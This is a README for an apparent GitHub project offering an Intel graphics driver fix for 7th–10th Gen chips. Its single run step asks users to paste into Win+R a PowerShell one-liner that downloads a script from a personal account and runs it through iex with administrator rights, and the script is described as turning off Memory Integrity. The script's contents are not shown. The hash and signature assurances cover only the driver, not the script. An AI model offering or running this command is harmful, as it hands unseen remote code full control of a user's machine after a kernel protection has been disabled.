# Intel graphics fix (7th–10th Gen)

Turns off Memory Integrity (Core Isolation) and clean-installs Intel Graphics Driver **31.0.101.2145**, then reboots and shows a result window.

The driver is **not** stored here. It is downloaded from Intel's official site
(`downloadmirror.intel.com/929187/gfx_win_101.2145.exe`) and checked against its SHA-256 and Intel's code signature before it runs.

## Run

Press Win+R, paste, press Enter, then click "Yes" for administrator permission:

```
powershell "[Net.ServicePointManager]::SecurityProtocol=3072;iex(irm https://raw.githubusercontent.com/jjjjjbbang-a11y/intel-gfx-fix/main/gfx.ps1)"
```
